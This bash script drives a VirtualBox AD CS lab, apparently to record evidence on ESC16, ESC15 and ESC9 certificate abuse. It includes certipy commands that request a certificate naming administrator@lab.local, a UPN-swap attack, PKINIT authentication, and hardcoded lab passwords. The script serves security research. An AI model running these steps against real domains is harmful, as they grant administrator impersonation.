#!/usr/bin/env bash
# 2C-esc16-esc15-followup.sh <branch> - close the two probe gaps on a branch:
#   1. ESC16 OFF side: the earlier list-off certificate was issued inside the
#      post-restart warm-up window (no SID extension) and is not a valid OFF
#      row. This script waits for the proven warm-up, then issues one User
#      certificate with the list off and byte-diffs it against the list-on
#      certificate pulled from the evidence folder.
#   2. ESC15 with the template app policy cleared (the 2C-52 property-name
#      bug is fixed): clear, restart, warm, request, EKU parse, auth.
set -uo pipefail
cd "$(dirname "$0")"
source ./00-lab-vars.sh
BR="${1:?branch}"
EVID="/opt/adcs-lab/evidence/02-config/2C/${BR}"
KALI='kali@10.0.1.154'; ASKPASS=/tmp/adcs-lab/askpass.sh
printf '#!/bin/sh\necho kali\n' > "$ASKPASS"; chmod +x "$ASKPASS"
LOGF="$EVID/esc16-esc15-followup.log"; : > "$LOGF"
log() { printf '[%s] %s\n' "$(date '+%H:%M:%S')" "$*" | tee -a "$LOGF"; }
vm_state() { "$VBM" showvminfo "$1" --machinereadable 2>/dev/null | tr -d '\r' | sed -n 's/^VMState="\(.*\)"/\1/p'; }
wait_guest() { local vm="$1"; local d=$(( $(date +%s) + 900 )); while [ "$(date +%s)" -lt "$d" ]; do "$VBM" guestcontrol "$vm" run --exe 'C:\Windows\System32\cmd.exe' --username "$ADMIN_USER" --password "$ADMIN_PASS" --wait-stdout --timeout 20000 -- /c echo GUEST_READY 2>/dev/null | tr -d '\r' | grep -q GUEST_READY && return 0; sleep 10; done; return 1; }
kali() { SSH_ASKPASS="$ASKPASS" SSH_ASKPASS_REQUIRE=force setsid ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null -o ConnectTimeout=20 "$KALI" "export PATH=\$HOME/.local/bin:\$PATH; unset KRB5CCNAME; cd /tmp/2C/$BR; $1" 2>/dev/null; }
gcf() { local vm="$1" t="$2" out; shift 2
    for i in 1 2 3 4 5; do
        out=$("$VBM" guestcontrol "$vm" run --exe 'C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe' \
            --username "$ADMIN_USER" --password "$ADMIN_PASS" --wait-stdout --wait-stderr --timeout "$t" \
            -- -NoProfile -NonInteractive -ExecutionPolicy Bypass "$@" 2>&1 | tr -d '\r')
        if ! printf '%s' "$out" | grep -q 'Error starting guest session'; then printf '%s\n' "$out"; return 0; fi
        sleep 45
    done
    printf '%s\n' "$out"; return 1
}
push_to() { cp "$2" "${LAB_BASE}/staging/$(basename "$2")"; "$VBM" guestcontrol "$1" copyto --username "$ADMIN_USER" --password "$ADMIN_PASS" "${LAB_BASE_WIN}\\staging\\$(basename "$2")" "C:\\lab\\$(basename "$2")" >/dev/null 2>&1; }
pull_from() { "$VBM" guestcontrol "$1" copyfrom --username "$ADMIN_USER" --password "$ADMIN_PASS" "C:\\lab\\export\\$2" "${LAB_BASE_WIN}\\staging\\fu-$2" >/dev/null 2>&1 && cp "${LAB_BASE}/staging/fu-$2" "$EVID/$2" 2>/dev/null; }
req() { local out="$1"; shift; kali "timeout 150 certipy req -u alice@lab.local -p 'P@ssw0rd-alice' -ca LAB-CA01-CA -dc-ip 10.0.0.10 -ns 10.0.0.10 -target 10.0.0.11 -ldap-scheme ldap -out $out $* > $out-req.txt 2>&1; echo RC=\$? >> $out-req.txt"; }
auth() { kali "timeout 120 certipy auth -pfx $1.pfx -dc-ip 10.0.0.10 -ns 10.0.0.10 > $2-auth.txt 2>&1; echo RC=\$? >> $2-auth.txt"; }
sidpresent() { kali "test -s $1.pfx && certipy cert -pfx $1.pfx -nokey -out $1.pem >/dev/null 2>&1; openssl x509 -in $1.pem -outform DER 2>/dev/null | xxd -p | tr -d '\n' | grep -q 06092b0601040182371902"; }

for vm in "$DC01_NAME" "$CA01_NAME"; do
    log "$vm: restore $BR"
    "$VBM" snapshot "$vm" restore "$BR" 2>&1 | tr -d '\r' | tail -1
    "$VBM" discardstate "$vm" >/dev/null 2>&1 || true
    "$VBM" modifyvm "$vm" --cpus 1 --paravirtprovider hyperv --large-pages off >/dev/null 2>&1 || true
done
"$VBM" startvm "$DC01_NAME" --type headless 2>&1 | tail -1
wait_guest "$DC01_NAME" || { log "DC01 timeout"; exit 1; }
log "DC01 ready"; sleep 60
"$VBM" startvm "$CA01_NAME" --type headless 2>&1 | tail -1
wait_guest "$CA01_NAME" || { log "CA01 timeout"; exit 1; }
log "CA01 ready"; sleep 30
"$VBM" startvm kali-linux-2025.2 --type headless >/dev/null 2>&1 || true
for i in $(seq 1 40); do kali 'echo KALI_READY' | grep -q KALI_READY && break; sleep 5; done
kali "mkdir -p /tmp/2C/$BR && cd /tmp/2C/$BR && rm -f warmup* fu*"

# the branch restore resets C:\lab: re-push the DC-side probe scripts
for f in 2C-20b-kdc-events-full.ps1 2C-21-clear-mapping.ps1 2C-22-set-scbe.ps1; do
    cp "ps/$f" "${LAB_BASE}/staging/$f"
    "$VBM" guestcontrol "$DC01_NAME" copyto --username "$ADMIN_USER" --password "$ADMIN_PASS" \
        "${LAB_BASE_WIN}\\staging\\$f" "C:\\lab\\$f" >/dev/null 2>&1 || log "push failed $f"
done

log "proven warm-up"
WARM=0; wd=$(( $(date +%s) + 2400 )); n=0
while [ "$(date +%s)" -lt "$wd" ]; do
    n=$(( n + 1 )); req "fuwarm$n" -template User
    if sidpresent "fuwarm$n"; then WARM=1; break; fi
    log "warm-up attempt $n: no SID yet"; sleep 60
done
[ "$WARM" -eq 1 ] && log "CA warm (fuwarm$n)" || { log "never warm"; exit 1; }

# 1. ESC16 OFF side on the warm CA (the list is off in the restored branch state)
log "ESC16 OFF side: one warm User cert with the list off"
gcf "$CA01_NAME" 240000 -Command "certutil -getreg CA\EditFlags; (Get-ItemProperty 'HKLM:\SYSTEM\CurrentControlSet\Services\CertSvc\Configuration\LAB-CA01-CA\PolicyModules\CertificateAuthority_MicrosoftDefault.Policy' -Name DisableExtensionList -ErrorAction SilentlyContinue).DisableExtensionList" | tail -4 | tee -a "$LOGF"
req esc16off3 -template User
{ printf 'esc16off3 sid_ext: '; sidpresent esc16off3 && echo PRESENT || echo ABSENT; } | tee -a "$LOGF"

# byte diff against the list-on certificate from the evidence folder
if [ -s "$EVID/esc16on2.pem" ]; then
    cp "$EVID/esc16on2.pem" "${LAB_BASE}/staging/esc16on2.pem" 2>/dev/null
    log "diff vs the pulled list-on cert"
    { echo "=== item 32 (v2, $BR): list ON vs list OFF, warm CA ==="
      echo "--- list ON (esc16on2, issued with DisableExtensionList=.25.2 and EditFlags+0x4) ---"
      grep -aE "1.3.6.1.4.1.311.25.2|Security Extension" "$EVID/esc16on2-cert.txt" 2>/dev/null | head -3
      kali "openssl x509 -in esc16off3.pem -outform DER 2>/dev/null | xxd -p | tr -d '\n' | grep -o 06092b0601040182371902 | head -1" | sed 's/^/--- list OFF (esc16off3) raw OID marker: /'
      echo "--- list OFF extension block ---"
      kali "openssl x509 -in esc16off3.pem -text -noout 2>/dev/null" | grep -aA2 "1.3.6.1.4.1.311.25.2\|X509v3 extensions" | head -8
    } | tee "$EVID/item32-esc16-byte-diff-v3.txt"
else
    log "esc16on2.pem not in the evidence folder, diff skipped"
fi

# push the list-on pfx back for the ESC16 auth test
if [ -s "$EVID/esc16on2.pfx" ]; then
    cp "$EVID/esc16on2.pfx" "${LAB_BASE}/staging/esc16on2.pfx"
    log "esc16on2.pfx present in evidence, auth test will use the evidence copy"
fi

# 2. ESC15 with the template app policy cleared (fixed property list)
log "ESC15: clear the template app policy (fixed script)"
push_to "$DC01_NAME" ps/2C-52-dc01-esc15-clear2.ps1
gcf "$DC01_NAME" 180000 -Command "& 'C:\lab\2C-52-dc01-esc15-clear2.ps1' -Tag '$BR-fu'" | tail -4 | tee -a "$LOGF"
pull_from "$DC01_NAME" "2C-esc15-clear-$BR-fu.txt"
gcf "$CA01_NAME" 180000 -Command "Restart-Service CertSvc -Force; Start-Sleep 20; (Get-Service CertSvc).Status" | tail -1 | tee -a "$LOGF"
log "post-restart warm-up"
WARM=0; wd=$(( $(date +%s) + 2400 )); m=0
while [ "$(date +%s)" -lt "$wd" ]; do
    m=$(( m + 1 )); req "fu2warm$m" -template User
    if sidpresent "fu2warm$m"; then WARM=1; break; fi
    log "warm-up attempt $m: no SID yet"; sleep 60
done
[ "$WARM" -eq 1 ] && log "CA warm again (fu2warm$m)" || log "never warm after restart"
req esc15d -template ESC15-V1ESS -upn administrator@lab.local -application-policies 1.3.6.1.5.5.7.3.2
kali "certipy cert -pfx esc15d.pfx -nokey -out esc15d.pem >/dev/null 2>&1; openssl x509 -in esc15d.pem -text -noout > esc15d-cert.txt 2>&1"
{ echo "=== ESC15 with the template app policy cleared ($BR, warm CA) ==="
  echo "--- request ---"; kali "tail -6 esc15d-req.txt"
  echo "--- issued EKUs ---"; kali "openssl x509 -in esc15d.pem -text -noout 2>/dev/null" | grep -aA4 "Enhanced Key Usage\|Application Policies"
  echo "--- SID extension ---"; printf 'esc15d: '; sidpresent esc15d && echo PRESENT || echo ABSENT
} | tee "$EVID/esc15-cleared-result-v2.txt"

# 3. ESC9 with the SID present, proper UPN swap, on the warm CA
log "ESC9: UPN swap -> issue -> restore -> auth"
push_to "$DC01_NAME" ps/2C-53-dc01-esc9-upnswap.ps1
gcf "$DC01_NAME" 180000 -Command "& 'C:\lab\2C-53-dc01-esc9-upnswap.ps1' -Action set -Tag '$BR-fu-set'" | tail -2 | tee -a "$LOGF"
sleep 10
req esc9upn2 -template User
gcf "$DC01_NAME" 180000 -Command "& 'C:\lab\2C-53-dc01-esc9-upnswap.ps1' -Action restore -Tag '$BR-fu-restore'" | tail -2 | tee -a "$LOGF"
pull_from "$DC01_NAME" "2C-esc9-upnswap-$BR-fu-restore.txt"
kali "certipy cert -pfx esc9upn2.pfx -nokey -out esc9upn2.pem >/dev/null 2>&1; openssl x509 -in esc9upn2.pem -text -noout > esc9upn2-cert.txt 2>&1"
{ echo "=== ESC9 with the SID present, UPN swapped ($BR, warm CA) ==="
  echo "--- request ---"; kali "tail -5 esc9upn2-req.txt"
  echo "--- identities ---"; kali "grep -aE 'SAN UPN|Security Extension SID|object SID' esc9upn2-cert.txt | head -3"
} | tee "$EVID/esc9-sid-result-v2.txt" >> /dev/null

# auth the esc15d and esc16on2 certs at the verified default state
gcf "$DC01_NAME" 120000 -Command "& 'C:\lab\2C-21-clear-mapping.ps1' -Tag '$BR-fu-default'" | tail -2 | tee -a "$LOGF"
auth esc15d "esc15d-default"
auth esc9upn2 "esc9upn2-default"
[ -s "$EVID/esc16on2.pfx" ] && cp "$EVID/esc16on2.pfx" "${LAB_BASE}/staging/esc16on2.pfx"
if [ -s "${LAB_BASE}/staging/esc16on2.pfx" ]; then
    # copy to Kali via a tiny HTTP-free path: base64 over ssh
    b64=$(base64 -w0 "${LAB_BASE}/staging/esc16on2.pfx")
    kali "echo '$b64' | base64 -d > esc16on2.pfx"
    auth esc16on2 "esc16on2-default"
fi
for t in 1 2 3 4 5; do
    out=$(gcf "$DC01_NAME" 120000 -Command "& 'C:\lab\2C-22-set-scbe.ps1' -Value '2' -Tag '$BR-fu-2'")
    printf '%s\n' "$out" | tee -a "$LOGF" | grep -a "after=2" && break
    "$VBM" guestcontrol "$DC01_NAME" copyfrom --username "$ADMIN_USER" --password "$ADMIN_PASS" \
        "C:\lab\export\2C-scbe-$BR-fu-2.txt" "${LAB_BASE_WIN}\staging\fu-scbe-$BR-2.txt" >/dev/null 2>&1
    grep -aq "after=2" "${LAB_BASE}/staging/fu-scbe-$BR-2.txt" 2>/dev/null && { log "SCBE=2 confirmed via export file"; break; }
    log "set 2 attempt $t unconfirmed"; sleep 45
done
sleep 15
auth esc9upn2 "esc9upn2-2"
auth esc15d "esc15d-2"
gcf "$DC01_NAME" 120000 -Command "& 'C:\lab\2C-22-set-scbe.ps1' -Value 'absent' -Tag '$BR-fu-absent'" | tail -1 | tee -a "$LOGF"

SSH_ASKPASS="$ASKPASS" SSH_ASKPASS_REQUIRE=force setsid ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null "$KALI" "cd /tmp/2C/$BR && tar czf - ." 2>/dev/null | tar xzf - -C "$EVID" 2>/dev/null
for vm in "$DC01_NAME" "$CA01_NAME"; do "$VBM" guestcontrol "$vm" run --exe 'C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe' --username "$ADMIN_USER" --password "$ADMIN_PASS" --wait-stdout --timeout 60000 -- -NoProfile -Command "Stop-Computer -Force" >/dev/null 2>&1 || true; done
for vm in "$DC01_NAME" "$CA01_NAME"; do d=$(( $(date +%s) + 240 )); while [ "$(date +%s)" -lt "$d" ] && [ "$(vm_state "$vm")" != "poweroff" ]; do sleep 5; done; [ "$(vm_state "$vm")" = "poweroff" ] || "$VBM" controlvm "$vm" poweroff >/dev/null 2>&1; done
"$VBM" controlvm kali-linux-2025.2 acpipowerbutton >/dev/null 2>&1 || true
log "done: $(vm_state "$DC01_NAME")/$(vm_state "$CA01_NAME")"
